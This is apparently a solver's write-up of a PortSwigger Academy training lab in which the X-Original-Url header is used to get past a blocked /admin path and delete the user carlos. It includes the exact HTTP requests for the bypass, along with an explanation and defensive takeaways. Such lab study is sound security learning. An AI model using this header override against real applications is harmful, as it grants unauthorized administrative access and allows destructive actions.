# URL-based access control can be circumvented

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 2 December 2026  
**Status:** Solved

---

## Lab Description

This lab has a URL-based access control on the admin panel.  
Direct requests to `/admin` are blocked, but the restriction can be bypassed using the `X-Original-Url` header.

The goal is to delete the user `carlos`.

---

## Tools Used

- Burp Suite Community Edition (Proxy + Repeater)

---

## Solution Steps

### 1. Confirm the restriction

Requesting `/admin` directly returns:

```
HTTP/2 403 Forbidden
"Access denied"
```

### 2. Bypass using X-Original-Url

Send a request to the root path and override the path with the header:

```http
GET / HTTP/2
Host: <lab-id>.web-security-academy.net
X-Original-Url: /admin
```

The server processes the request as if it was sent to `/admin`.

### 3. Delete carlos

```http
GET /?username=carlos HTTP/2
Host: <lab-id>.web-security-academy.net
X-Original-Url: /admin/delete
```

The lab is solved.

---

## Why the Payload Works

The application front-end (or a reverse proxy) blocks requests whose path starts with `/admin`.  
However, it trusts the `X-Original-Url` (or similar) header and uses its value for the actual routing/authorization decision.

By setting the real path to something allowed (`/`) and putting the sensitive path in the header, the access control is bypassed.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Direct /admin is forbidden

![403 Forbidden](02-admin-forbidden.png)

### Successful delete with X-Original-Url

![Delete via header](03-x-original-url-delete.png)

### Testing the header

![Header test](04-x-original-url-test.png)

---

## Key Takeaways

- Headers such as `X-Original-Url`, `X-Rewrite-Url`, `X-Forwarded-For`, etc. are frequently trusted by applications and proxies.
- Always test whether access-control decisions are based on the real request path or on a header.
- URL-based controls are weak if they can be overridden by client-controlled headers.

---

## References

- [PortSwigger – Access control vulnerabilities](https://portswigger.net/web-security/access-control)
- [Lab link](https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented)
